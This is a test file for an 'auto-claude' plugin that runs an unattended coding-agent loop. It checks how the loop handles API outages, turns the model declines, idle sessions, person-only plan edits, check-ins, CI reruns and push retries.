    w.verdicts.push('{"verdict": "ok", "reason": "implements f"}')
    await turnStart($)
    await turnEnd($)
    for (let i = 0; i < 40 && w.merged.length === 0; i++) await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(1)
  })

  test('a line whose job died is asked about at each retry and told once; the hours nobody could look are not its own', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await waits($, w, `- [ ] train :: check: true :: after: ${DONE} :: alive: ${JOB} :: within: 90m\n`)
    await meet($, w)
    await turnEnd($)
    await w.clock.advance(TICK)
    w.cmdExit.set(JOB, 1)
    await refusing($, w, 4 * 120)
    expect(w.prompts.filter(p => p.includes('A wait looks dead')).length).toBeGreaterThan(8)
    expect(w.notifies.filter(n => n.includes('looks dead'))).toHaveLength(1)
    expect(w.files.get(GOALS)).toContain('- [ ] train')
    expect(await status($)).toContain('auto-claude on')
  })

  test('a shipping question the API refused is put again, and the PR is not held for it', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.gitGone = true
    await waits($, w, `- [ ] train :: check: true :: after: ${DONE} :: alive: ${JOB}\n`)
    await meet($, w)
    await turnEnd($)
    await refusing($, w, 100)
    expect(w.prompts.filter(p => p.includes('Shipping is stuck')).length).toBeGreaterThan(1)
    expect(w.notifies.some(n => n.includes('held:'))).toBe(false)
  })

  test('an evaluator that gives no answer blocks nothing: the milestone is judged again', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    let seen = w.prompts.length
    for (let i = 0; i < 120; i++) {
      await w.clock.advance(TICK)
      if (w.prompts.length === seen) continue
      seen = w.prompts.length
      w.verdicts = ['throw', 'throw']
      await turnStart($)
      await $.classic.Stop(STOP)
      await turnEnd($)
    }
    expect(w.files.get(GOALS)).toBe(QUEUE)
    expect(w.files.get(LOG)).toContain('"event":"unjudged"')
    w.verdicts = []
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.files.get(GOALS)).toContain('- [x] add() returns a+b')
  })

  test('a verdict that cannot be read is asked for once more at once; still unreadable, the milestone is judged again later and no wake is lost', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    const met = '{"clauses": [{"clause": "the goal", "evidence": "tests pass", "met": true}], "met": true, "reason": "tests pass"}'
    await planned($, w)
    w.verdicts.push(met.slice(0, 60), met.slice(0, 60))
    await turnStart($)
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    await turnEnd($)
    expect(w.files.get(LOG)).toContain('no readable verdict')
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(w.prompts.filter(p => p.includes('the judge of the last Stop gave no answer'))).toHaveLength(1)
    expect(w.prompts.filter(p => p.includes('wake 1/3'))).toHaveLength(0)
    w.verdicts.push(met.slice(0, 60), met)
    await turnStart($)
    await $.classic.Stop(STOP)
    expect(w.files.get(GOALS)).toContain('- [x] add() returns a+b')
  })

  test('a reload ends no outage: no wake is spent on it and the person hears once', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    await turnEnd($)
    // The wake whose turn is refused first is given back.
    await refusing($, w, 10)
    for (let k = 0; k < 5; k++) {
      await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
      await refusing($, w, 40)
    }
    expect(w.files.get(GOALS)).toBe(QUEUE)
    expect(w.notifies.filter(n => n.includes('the API refuses every turn'))).toHaveLength(1)
    expect(w.prompts.filter(p => p.includes('wake 2/3'))).toHaveLength(0)
  })

  test('a stop forgets it: a later start is not met by its reminders', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await refuse($)
    await cmd($, 'stop')
    await w.clock.advance(600 * MIN)
    const before = w.prompts.length
    await cmd($, 'start --once')
    await w.clock.advance(TICK)
    expect(w.prompts.slice(before).filter(p => p.includes('Reminder'))).toHaveLength(0)
    expect(await status($)).not.toContain('the API refuses')
  })

  test('a landing wait behind a PR that awaits the person is not late', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    const LANDS = 'git cat-file -e origin/main:docs/set.json'
    w.cmdExit.set(LANDS, 1)
    w.nameStatus = 'M\t.github/workflows/ci.yml'
    await waits($, w, `- [ ] train on the set :: check: true :: after: ${LANDS} :: within: 60m\n`)
    await meet($, w)
    await turnEnd($)
    for (let i = 0; i < 300; i++) await idleTick($, w)
    expect(w.files.get(GOALS)).toContain('- [ ] train on the set')
    expect(w.prompts.some(p => p.includes('A wait looks'))).toBe(false)
  })
})

describe('the model declines a turn (1.83.0)', () => {
  const FLAGGED = 'API Error: safeguards flagged this message'
  const status = async ($: Engine) => String((await cmd($, 'status')).text)
  const fails = ($: Engine, error = 'invalid_request', text = FLAGGED) => $.classic.StopFailure({ error, last_assistant_message: text } as never)
  const ends = ($: Engine, reason: string, refusal?: object) => $.turn.complete({ answer: '', reason, ...(refusal !== undefined ? { refusal } : {}), turnId: 't', durationMs: 1, isAborted: reason === 'aborted' } as never)
  const EXPLAINED = { category: 'cyber', explanation: 'reads like an exploit' }
  // Ticks in which every prompt opens a turn the model declines, until `over`.
  async function declining($: Engine, w: W, ticks: number, over: () => boolean, one = async () => {
    await fails($)
    await ends($, 'refusal', EXPLAINED)
  }) {
    let seen = w.prompts.length
    for (let i = 0; i < ticks && !over(); i++) {
      await w.clock.advance(TICK)
      if (w.prompts.length > seen && !over()) {
        await turnStart($)
        await one()
      }
      seen = w.prompts.length
    }
  }
  const api = (w: W) => w.notifies.filter(n => n.includes('the API refuses') || n.includes('the API answers again'))

  test('in either order of its events it is no outage, nobody is told of one, and the log names it', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    await fails($)
    await ends($, 'refusal', EXPLAINED)
    expect(await status($)).not.toContain('the API refuses')
    await turnStart($)
    await ends($, 'refusal', EXPLAINED)
    await fails($)
    await w.clock.advance(TICK)
    expect(await status($)).not.toContain('the API refuses')
    expect(api(w)).toEqual([])
    const log = (w.files.get(LOG) ?? '').split('\n')
    expect(log.filter(l => l.includes('"event":"api-error"'))).toEqual([])
    expect(log.filter(l => l.includes('"event":"declined"')).map(l => JSON.parse(l))).toMatchObject([{ goal: 'add() returns a+b', turns: 1, reason: 'reads like an exploit' }, { turns: 2 }])
  })

  test('the line is held with who declined it and why, the next is built; a second in a row stops the run with that line open', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    await fails($)
    await ends($, 'refusal', EXPLAINED)
    await declining($, w, 240, () => (w.files.get(GOALS) ?? '').includes('- [!] add()'))
    expect(w.files.get(GOALS)).toMatch(/- \[!\] add\(\) returns a\+b .*the model declined its last 4 turns \(reads like an exploit\)/)
    expect(w.notifies.some(n => n.includes('add() returns a+b') && n.includes('the model declined'))).toBe(true)
    await w.clock.advance(TICK)
    expect(w.adds.at(-1)).toContain(WT2)
    await turnStart($)
    await fails($)
    await ends($, 'refusal')
    let off = false
    for (let i = 0; i < 12 && !off; i++) {
      await declining($, w, 20, () => false)
      off = (await status($)).includes('phase stopped')
    }
    expect(off).toBe(true)
    expect(w.files.get(GOALS)).toMatch(/- \[ \] sub\(\) returns a-b/)
  })

  test('with no explanation from the API the error text is the reason, also when it comes after the turn has ended', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const late = async () => {
      await Promise.all([ends($, 'refusal', { category: null, explanation: null }), fails($)])
      await fails($)
    }
    await turnStart($)
    await late()
    await declining($, w, 240, () => (w.files.get(GOALS) ?? '').includes('- [!] add()'), late)
    expect(w.files.get(GOALS)).toContain(`the model declined its last 4 turns (${FLAGGED})`)
    expect(api(w)).toEqual([])
  })

  test('it ends an outage, which a person then hears is over', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await refuse($)
    expect(await status($)).toContain('the API refuses')
    await turnStart($)
    await fails($)
    await ends($, 'refusal')
    expect(await status($)).not.toContain('the API refuses')
    expect(api(w).filter(n => n.includes('answers again'))).toHaveLength(1)
  })

  test('the same word for a request the API will not take stays an outage: at the end of its turn, or 10 s on when no end comes', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    await fails($, 'invalid_request', 'prompt is too long')
    expect(await status($)).not.toContain('the API refuses')
    await ends($, 'error')
    expect(await status($)).toContain('invalid_request: prompt is too long')
    await turnStart($)
    await turnEnd($)
    expect(await status($)).not.toContain('the API refuses')
    await turnStart($)
    await fails($, 'invalid_request', 'prompt is too long')
    await w.clock.advance(11_000)
    await ends($, 'error')
    expect((w.files.get(LOG) ?? '').match(/"event":"api-error"/g)).toHaveLength(2)
    expect((w.files.get(LOG) ?? '').match(/"fails":1/g)).toHaveLength(2)
  })

  test('a turn the person interrupted begins no outage, ends none, and is not a declined one', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    await fails($)
    await ends($, 'aborted')
    await w.clock.advance(TICK)
    expect(await status($)).not.toContain('the API refuses')
    await refuse($)
    await turnStart($)
    await ends($, 'aborted')
    expect(await status($)).toContain('the API refuses')
    expect(w.files.get(LOG)).not.toContain('"event":"declined"')
  })

  test('a plan the model declines ends after the usual reminders, with why', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    await w.clock.advance(200)
    await turnStart($)
    await fails($)
    await ends($, 'refusal', EXPLAINED)
    let off = false
    for (let i = 0; i < 20 && !off; i++) {
      await declining($, w, 20, () => false)
      off = (await status($)).includes('phase stopped')
    }
    expect(off).toBe(true)
    expect(await status($)).toMatch(/no plan was accepted after 3 reminders: the model declined its last \d turns \(reads like an exploit\)/)
    expect(api(w)).toEqual([])
  })
})

describe('the person\'s word reaches the plan (1.80.0)', () => {
  const PLANF = '/repo/.claude/auto-plan.md'
  const NOT_SAID = 'no message of theirs opened this turn'
  const call = async ($: Engine, input: Record<string, unknown>) => (await $.tool.call(input as never)) as { deny?: string; context?: readonly string[] }
  const edit = async ($: Engine, file_path: string, old_string: string, new_string: string, agentId?: string) => (await call($, { tool: 'Edit', file_path, old_string, new_string, ...(agentId !== undefined ? { agentId } : {}) })).deny
  const decide = ($: Engine, agentId?: string) => edit($, PLANF, '## Decisions\n', '## Decisions\n- the person: floats too\n', agentId)
  const types = ($: Engine, text: string, kind = 'composer', command?: { name: string; args: string }) => $.prompt.submit({ text, origin: { kind, name: 'x' }, ...(command !== undefined ? { command } : {}) } as never)
  const opens = ($: Engine, text: string) => $.turn.start({ text, turnId: 't' } as never)
  const bash = async ($: Engine, command = 'git status') => (await call($, { tool: 'Bash', command })).deny

  // 2026-12-31T09:12Z: a decision was typed into a milestone's turn, and its edit of the plan was refused 26 s later.
  test('with Edit or Write, pending lines and Decisions only, and only in that turn', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    expect(await decide($)).toContain(NOT_SAID)
    await types($, 'handle floats too, stop asking')
    expect(await decide($)).toBeUndefined()
    expect(await edit($, PLANF, 'add and sub work', 'add works')).toContain('only ## Decisions may change')
    expect(await edit($, PLANF, '“Decisions”', 'x')).toContain('copy the text exactly')
    expect(await edit($, GOALS, 'sub() returns a-b ::', 'sub() returns a-b for floats too ::')).toBeUndefined()
    expect(await edit($, GOALS, 'add() returns a+b', 'add() exists')).toContain('the line being built')
    expect(await edit($, GOALS, '- [ ] sub()', '- [x] sub()')).toContain('not marked done')
    const write = async (content: string) => (await call($, { tool: 'Write', file_path: GOALS, content })).deny
    expect(await write(`${w.files.get(GOALS)}- [ ] mul() returns a*b :: check: true\n`)).toBeUndefined()
    expect(await write('- [ ] mul() returns a*b :: check: true\n')).toContain('the line being built')
    expect(await edit($, '/repo/src/a.py', 'a', 'b')).toContain("goal's worktree")
    expect(await decide($, 'sub1')).toContain("goal's worktree")
    expect(await bash($, `echo x >> ${GOALS}`)).toContain('with the Edit tool')
    expect(await bash($, `mkdir -p ${WT1}/t/.claude && echo x > ${WT1}/t/.claude/goals.md`)).toBeUndefined()
    await turnEnd($)
    await turnStart($)
    expect(await decide($)).toContain(NOT_SAID)
    await turnEnd($)
    await types($, 'drop floats')
    await opens($, 'drop floats')
    expect(await decide($)).toBeUndefined()
    expect(w.files.get(LOG)).toContain('"event":"person-edit"')
  })

  test('only the person gives their word: no plugin, peer or bare command, and no prompt that happens to hold it', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    for (const kind of ['plugin', 'peer', 'task-notification', 'sdk', 'unclassified']) {
      await types($, 'the person wants floats', kind)
      expect(await decide($)).toContain(NOT_SAID)
    }
    await types($, '/auto-claude status', 'composer', { name: 'auto-claude', args: 'status' })
    await types($, '/compact', 'composer', { name: 'compact', args: '' })
    expect(await decide($)).toContain(NOT_SAID)
    await turnEnd($)
    await types($, 'go on')
    await opens($, '[auto-claude loop] Continuing: the run may go on with this milestone')
    expect(await decide($)).toContain(NOT_SAID)
  })

  test('a message typed as the turn ends opens the next one and counts there; one that was read does not count again', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    await bash($)
    await w.clock.advance(1_000)
    await types($, 'use floats')
    await turnEnd($)
    await opens($, 'use floats')
    expect(await decide($)).toBeUndefined()
    await turnEnd($)
    await opens($, 'use floats')
    expect(await decide($)).toContain(NOT_SAID)
    await w.clock.advance(1_000)
    await types($, 'and ints')
    await w.clock.advance(1_000)
    await bash($)
    await turnEnd($)
    await opens($, 'and ints')
    expect(await decide($)).toContain(NOT_SAID)
  })

  test('a Stop the loop blocks goes on as the unattended run, unless the message is still unread', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    w.checkExit = 1
    await types($, 'use floats')
    await opens($, 'use floats')
    expect(await decide($)).toBeUndefined()
    await $.classic.Stop(STOP)
    expect(await decide($)).toContain(NOT_SAID)
    await w.clock.advance(1_000)
    await types($, 'and ints')
    await $.classic.Stop(STOP)
    expect(await decide($)).toBeUndefined()
  })

  test('an allowed edit still carries a check-in opened meanwhile, and a check-in gives their word by itself', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    await types($, 'use floats')
    await cmd($, 'check')
    const ran = await call($, { tool: 'Edit', file_path: PLANF, old_string: '## Decisions\n', new_string: '## Decisions\n- x\n' })
    expect(ran.deny).toBeUndefined()
    expect((ran.context ?? []).join('\n')).toContain('Check-in:')
    await turnEnd($)
    await turnStart($)
    expect(await decide($)).toContain(NOT_SAID)
    await cmd($, 'check')
    await bash($)
    expect(await decide($)).toBeUndefined()
  })
})

describe('the watchdog (P2, P4, P5)', () => {
  test('a milestone whose session sits idle is prompted again at 1, 3 and 6 min, then blocked, and the run goes on', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const wakes = () => w.prompts.filter(p => p.includes('the session sat idle') && p.includes('Milestone #1'))
    // The model ended its turn without a stop the loop could judge.
    await turnStart($)
    await turnEnd($)
    await w.clock.advance(TICK)
    expect(wakes()).toHaveLength(0)
    // Ticks are 30 s apart: the first one past 1 min of quiet wakes it.
    await w.clock.advance(2 * TICK)
    expect(wakes()).toHaveLength(1)
    expect(wakes()[0]).toContain('Milestone #1: add() returns a+b')
    expect(wakes()[0]).toContain('wake 1/3')
    // Busy turns are not quiet.
    await turnStart($)
    await w.clock.advance(30 * MIN)
    expect(wakes()).toHaveLength(1)
    await turnEnd($)
    for (let i = 0; i < 60 && !w.adds.at(-1)!.includes(WT2); i++) await idleTick($, w)
    expect(wakes()).toHaveLength(3)
    // Still nothing after the third: the milestone is blocked and the next one starts.
    expect(w.files.get(GOALS)).toMatch(/- \[!\] add\(\) returns a\+b .*did not work on it after 3 prompts/)
    expect(w.adds.at(-1)).toContain(WT2)
    expect(w.notifies.some(n => n.includes('blocked: add() returns a+b') && n.includes('going on'))).toBe(true)
  })

  // 2026-12-30T17:13Z: a prepaid balance ran out, every turn ended in a
  // 402, nine milestones were blocked in a row and a planning run stopped, over 6.2 h.
  test('a refused API blocks nothing for 6 h: the same milestone is tried every 15 min, the person hears once, and it goes on when the API answers', { timeoutMs: 300_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await refuse($)
    let seen = w.prompts.length
    for (let i = 0; i < 6 * 120; i++) {
      await w.clock.advance(TICK)
      if (w.prompts.length > seen) await refuse($)
      seen = w.prompts.length
    }
    const tried = w.prompts.filter(p => p.includes('the API refused the last turn'))
    // At 1 and 6 min, then every 15 min or so.
    expect(tried.length).toBeGreaterThan(20)
    expect(tried.length).toBeLessThan(28)
    expect(tried.every(p => p.includes('Milestone #1'))).toBe(true)
    expect(w.files.get(GOALS)).toBe(QUEUE)
    expect(w.adds).toHaveLength(1)
    expect(w.notifies.filter(n => n.includes('the API refuses every turn') && n.includes('This one needs you'))).toHaveLength(1)
    expect(w.notifies.some(n => n.includes('blocked:'))).toBe(false)
    expect((await cmd($, 'status')).text).toContain('the API refuses every turn')
    expect(w.files.get('/repo/.claude/auto-activity.log')).toContain('"state":"api-down"')
    // The balance is back: the next turn answers, and the milestone is judged as ever.
    await turnStart($)
    await turnEnd($)
    expect(w.notifies.some(n => n.includes('the API answers again after 6'))).toBe(true)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(w.files.get(GOALS)).toContain('- [x] add() returns a+b')
  })

  test('one failed turn counts once whether StopFailure or turn.complete comes first, and an answer cut at its length is no outage', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const errors = () => (w.files.get(LOG) ?? '').split('\n').filter(l => l.includes('"event":"api-error"')).length
    await refuse($, 'overloaded', 'API Error: 529 Overloaded')
    expect(errors()).toBe(1)
    // A passing error is not told at once.
    expect(w.notifies.some(n => n.includes('the API refuses'))).toBe(false)
    await turnStart($)
    await $.turn.complete({ answer: '', reason: 'error', turnId: 't', durationMs: 1, isAborted: false } as never)
    await $.classic.StopFailure({ error: 'overloaded', error_details: 'busy' } as never)
    expect(errors()).toBe(2)
    await turnStart($)
    await $.classic.StopFailure({ error: 'max_output_tokens' } as never)
    await $.turn.complete({ answer: 'x', reason: 'answer', turnId: 't', durationMs: 1, isAborted: false } as never)
    expect(errors()).toBe(2)
    expect((await cmd($, 'status')).text).not.toContain('the API refuses')
  })

  test('a planning run whose turns the API refuses is not stopped after three reminders', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    await w.clock.advance(200)
    await refuse($)
    let seen = w.prompts.length
    for (let i = 0; i < 240; i++) {
      await w.clock.advance(TICK)
      if (w.prompts.length > seen) await refuse($)
      seen = w.prompts.length
    }
    expect((await cmd($, 'status')).text).not.toContain('no plan was accepted')
    expect(w.prompts.filter(p => p.includes('Reminder')).length).toBeGreaterThan(5)
  })

  // 2026-12-30T10:41Z: after an interrupt the session held its queue; no wake opened a turn,
  // and three milestones were blocked in 38 min.
  test('prompts no turn opens for block nothing: told once, then tried hourly, and wakes count again once a turn opens', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    await turnEnd($)
    for (let i = 0; i < 360; i++) await w.clock.advance(TICK)
    expect(w.files.get(GOALS)).toBe(QUEUE)
    expect(w.adds).toHaveLength(1)
    expect(w.notifies.filter(n => n.includes("opens no turn for the run's prompts"))).toHaveLength(1)
    expect(w.prompts.filter(p => p.includes('the session sat idle')).length).toBeLessThan(8)
  })

  // 2026-12-29T15:53Z: woken as idle 6 s after a tool call, four milestones blocked under work.
  test('a session whose tools are called is at work though the driver saw no turn begin', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    await turnEnd($)
    for (let i = 0; i < 60; i++) {
      await $.tool.call({ tool: 'Bash', command: 'git status' } as never)
      await w.clock.advance(TICK)
    }
    expect(w.prompts.filter(p => p.includes('the session sat idle'))).toHaveLength(0)
    expect(w.files.get(GOALS)).toBe(QUEUE)
  })

  test('a second milestone in a row the session does nothing with stops the run and stays open', { timeoutMs: 60_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    for (let i = 0; i < 160; i++) await idleTick($, w)
    expect(w.files.get(GOALS)).toMatch(/- \[!\] add\(\) returns a\+b/)
    expect(w.files.get(GOALS)).toContain('- [ ] sub() returns a-b')
    expect((await cmd($, 'status')).text).toContain('the milestone before it ended the same way')
  })

  test('a stop being judged or a retry being armed is not quiet', async ($, on) => {
    const w = world(on)
    await planned($, w)
    // Five unmet stops in one turn: stuck, with a retry armed for 2 min.
    for (let i = 0; i < 4; i++) expect((await $.classic.Stop({ ...STOP })).block).toBeDefined()
    w.checkExit = 1
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    await w.clock.advance(2 * MIN + 1_200)
    expect(w.prompts.filter(p => p.includes('Retry 1/2'))).toHaveLength(1)
    expect(w.prompts.filter(p => p.includes('the session sat idle'))).toHaveLength(0)
  })

  // The check-in (1.75.0).
  const ask = async ($: Engine, agentId?: string) => (await $.tool.call({ tool: 'AskUserQuestion', questions: [], ...(agentId !== undefined ? { agentId } : {}) } as never)) as { deny?: string; context?: readonly string[] }
  const bash = async ($: Engine, agentId?: string) => (await $.tool.call({ tool: 'Bash', command: 'git status', ...(agentId !== undefined ? { agentId } : {}) } as never)) as { deny?: string; context?: readonly string[] }
  const checkNow = async ($: Engine, kind = 'composer', args = '') => (await $.command.run({ command: 'auto-claude-check', args, origin: { kind, name: 'x' }, presentation: { isFullscreen: false, columns: 80 } } as never)).text ?? ''
  const checkIns = (w: W) => w.prompts.filter(p => p.startsWith('[auto-claude] Check-in:'))
  const turnOf = ($: Engine, text: string) => $.turn.start({ text, turnId: 'c' } as never)

  test('check: typed while the session is idle, it submits the check-in; its turn may ask, a subagent may not, and its Stop closes it', async ($, on) => {
    const w = world(on)
    await planned($, w)
    expect((await ask($)).deny).toContain('nobody can answer')
    expect((await cmd($, 'check the deploy too')).text).toBe('Check-in: Claude says where the run stands and asks what is yours to decide.')
    await w.clock.advance(200)
    expect(checkIns(w)).toHaveLength(1)
    expect(checkIns(w)[0]).toContain('They added: the deploy too')
    await turnOf($, `The auto-claude plugin sent a message:\n${checkIns(w)[0]}`)
    expect((await ask($)).deny).toBeUndefined()
    expect((await ask($, 'sub')).deny).toContain('nobody can answer')
    expect((await $.tool.call({ tool: 'EnterPlanMode' } as never)).deny).toContain('plan mode')
    expect((await $.tool.call({ tool: 'ScheduleWakeup' } as never)).deny).toContain('do not wait')
    await $.classic.Stop(STOP)
    expect((await ask($)).deny).toContain('nobody can answer')
  })

  test('check: typed in the middle of a turn, the next main-thread tool result carries it once, and it closes after 20 min', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    expect(await checkNow($)).toContain('next tool result')
    expect(await checkNow($)).toContain('already on its way')
    expect((await bash($, 'sub')).context).toBeUndefined()
    expect((await bash($)).context?.at(-1)).toContain('[auto-claude] Check-in:')
    expect((await bash($)).context).toBeUndefined()
    expect((await ask($)).deny).toBeUndefined()
    await w.clock.advance(21 * MIN)
    expect((await ask($)).deny).toContain('nobody can answer')
    await turnEnd($)
    expect(checkIns(w)).toHaveLength(0)
  })

  test('check: a turn that ends with no tool call after it submits it as a prompt, and a kickoff turn ahead of it does not use it up', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await turnStart($)
    await checkNow($)
    await $.classic.Stop(STOP)
    await turnEnd($)
    await w.clock.advance(200)
    expect(checkIns(w)).toHaveLength(1)
    await turnOf($, '[auto-claude loop] Milestone #1: add() returns a+b')
    await $.classic.Stop(STOP)
    await turnEnd($)
    await turnOf($, checkIns(w)[0]!)
    expect((await ask($)).deny).toBeUndefined()
    // Interrupted: no Stop comes, the end of the turn closes it.
    await turnEnd($)
    expect((await ask($)).deny).toContain('nobody can answer')
    expect(checkIns(w)).toHaveLength(1)
  })

  test('check: only the person opens it, in the session that runs the run; it outlives a reload', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect(await checkNow($)).toContain('No auto-claude run')
    await planned($, w)
    expect(await checkNow($, 'plugin')).toContain('Refused')
    expect((await ask($)).deny).toContain('nobody can answer')
    await turnStart($)
    await checkNow($)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect((await bash($)).context?.at(-1)).toContain('[auto-claude] Check-in:')
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect((await ask($)).deny).toBeUndefined()
    w.sessionId = 'other'
    expect(await checkNow($)).toContain('belongs to another session')
  })

  test('check: the bare words as a message open it; other messages and other origins pass through', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    const say = (text: string, kind = 'composer') => $.prompt.submit({ text, origin: { kind, name: 'x' } } as never) as Promise<{ text?: string; drop?: string }>
    expect((await say('auto-claude check why did CI fail?')).drop).toBeUndefined()
    expect((await say('auto-claude check', 'plugin')).drop).toBeUndefined()
    await w.clock.advance(200)
    expect(checkIns(w)).toHaveLength(0)
    expect((await ask($)).deny).toContain('nobody can answer')
    // Idle: the message itself carries the check-in, and is not dropped.
    expect(await say(' Auto-Claude check ')).toMatchObject({ text: ' Auto-Claude check ' })
    expect(w.promptContexts.at(-1)?.at(-1)).toContain('[auto-claude] Check-in:')
    await turnOf($, ' Auto-Claude check ')
    expect((await ask($)).deny).toBeUndefined()
    await $.classic.Stop(STOP)
    await turnEnd($)
    expect((await ask($)).deny).toContain('nobody can answer')
    // In a turn: the message goes on, and the next tool result carries the check-in.
    await turnStart($)
    expect(await say('auto-claude check')).toMatchObject({ text: 'auto-claude check' })
    expect((await bash($)).context?.at(-1)).toContain('[auto-claude] Check-in:')
  })

  test('a run clears a session /goal when it starts and refuses ProposeGoal and questions while it runs (P5)', async ($, on) => {
    const w = world(on)
    w.commandNames = ['goal']
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    expect((await $.tool.call({ tool: 'AskUserQuestion', questions: [] } as never)).deny).toBeUndefined()
    await cmd($, 'start')
    await w.clock.advance(200)
    expect(w.commands).toContain('goal clear')
    // Even while planning: nobody answers, and a session goal would hold the loop.
    expect((await $.tool.call({ tool: 'AskUserQuestion', questions: [] } as never)).deny).toContain('nobody can answer')
    expect((await $.tool.call({ tool: 'ProposeGoal', condition: 'x' } as never)).deny).toContain('session goal would block it')
    expect((await $.tool.call({ tool: 'EnterPlanMode' } as never)).deny).toContain('plan mode')
  })

  test('where the engine has no /goal, nothing is run to clear one', async ($, on) => {
    const w = world(on)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    await w.clock.advance(200)
    expect(w.commands.filter(c => c.startsWith('goal'))).toEqual([])
  })

  test('an SSH remote that refuses the push is pushed over https instead (P2)', async ($, on) => {
    const w = world(on)
    w.github = true
    w.sshDenied = true
    await planned($, w)
    await meet($, w)
    expect(w.merged).toHaveLength(0)
    // An SSH push refused: the next one goes over https.
    await w.clock.advance(TICK)
    expect(w.pushes.some(p => p.includes('push -u https://github.com/o/r.git'))).toBe(true)
    expect(w.merged).toHaveLength(1)
  })

  test('an error no remedy clears goes to the model at 5 checks, is held at 10, and a second hold for one cause stops the run', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.gitGone = true
    await planned($, w)
    await meet($, w)
    // Milestone 2 is built meanwhile, stacked on milestone 1's branch.
    expect(w.adds.at(-1)).toBe(`git -C /repo worktree add ${WT2} -b ${BR2} ${BR1}`)
    const asked = () => w.prompts.filter(p => p.includes('[auto-claude] Shipping is stuck'))
    for (let i = 0; i < 5; i++) await w.clock.advance(TICK)
    // The session is building milestone 2: the diagnosis waits for it.
    expect(asked()).toHaveLength(0)
    await turnStart($)
    await meet($, w)
    await w.clock.advance(TICK)
    expect(asked()).toHaveLength(1)
    expect(asked()[0]).toContain('ENOENT')
    expect(asked()[0]).toContain('Do not merge or deploy')
    // Ten checks are not enough on their own: the error must also have lasted 15 min.
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.includes('held: add() returns a+b'))).toBe(false)
    for (let i = 0; i < 26; i++) await w.clock.advance(TICK)
    expect(w.notifies.some(n => n.startsWith('auto-claude (repo): held: add() returns a+b') && n.includes('going on'))).toBe(true)
    // Milestone 2 goes next, rebased off milestone 1's commits, and hits the same wall: the run stops instead of holding every milestone.
    expect(w.rebases).toContain(`git -C ${WT2} rebase --onto origin/main tip-of-${BR1}`)
    for (let i = 0; i < 32; i++) await w.clock.advance(TICK)
    expect(w.notifies.at(-1)).toContain('stopped: 2 milestones in a row were held for one cause (push)')
    expect((await cmd($, 'status')).text).toContain('phase stopped')
  })

  test('a CI that does not finish is re-run once, then held, and the run goes on (P1)', { timeoutMs: 180_000, options: { ciPollSec: 120 } }, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    w.runList = '[{"databaseId": 91, "status": "queued"}]'
    await planned($, w)
    await meet($, w)
    for (let i = 0; i < 5; i++) await w.clock.advance(5 * MIN)
    expect(w.runs.some(r => r.includes('gh run cancel 91'))).toBe(false)
    // Every run still queued after 30 min: no runner will take it.
    for (let i = 0; i < 2; i++) await w.clock.advance(5 * MIN)
    const rerun = w.runs.find(r => r.startsWith('bash -lc gh run cancel 91'))
    expect(rerun).toContain("gh run rerun 91 '--repo' 'o/r'")
